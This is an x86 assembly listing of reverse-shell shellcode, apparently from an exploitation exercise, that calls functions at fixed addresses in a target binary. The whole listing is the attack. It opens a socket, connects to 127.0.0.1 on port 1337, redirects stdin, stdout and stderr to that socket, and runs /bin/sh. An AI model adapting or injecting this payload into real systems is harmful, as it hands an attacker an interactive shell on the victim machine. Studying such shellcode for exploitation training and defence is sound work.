SUB ESP, 256 # Ensures safe use of the stack
PUSH 0X00
PUSH 0x01    # SOCK_STREAM (credit- IDA)
PUSH 0x02    # AF_INET (credit- IDA)
MOV EDI, 0x08048730   # Address of socket()
CALL EDI    # Call socket()
MOV ESI, EAX # Saving socket's fd in ESI (rellying on calling conventions)


PUSH 0x0100007f     # IP = 127.0.0.1 
PUSH WORD PTR 0x3905    # PORT = 1337  (short in big-endian) 
PUSH WORD PTR 0x02     # AF_INET
MOV EBX, ESP    # Pointer to sockaddr_in

PUSH 0x10   # Size of sockaddr_in
PUSH EBX    # Pointer to sockaddr_in
PUSH ESI # Socket's fd
MOV EDI, 0x08048750   # Address of connect()
CALL EDI    # Call connect()


MOV ECX, 0
_DUP2_LOOP:  # Redirecting STDIN, STDOUT and STDERR to the socket
    PUSH ECX    # STDIN, STDOUT or STDERR
    PUSH ESI    # Socket's fd
    MOV EDI, 0x08048600    # Address of dup2()
    CALL EDI    # Call dup2()
    INC ECX
    CMP ECX, 3
    JL _DUP2_LOOP

MOV ECX, 0
PUSH ECX    # '\0'
PUSH 0x68732f2f     # '/sh'
PUSH 0x6e69622f     # '/bin'
MOV EBX, ESP    # EBX -> "/bin/sh"
PUSH ECX    # arg -> NULL  
PUSH EBX
MOV EDI, 0x080486d0     # Address of execv() 
CALL EDI    # Call execv()    
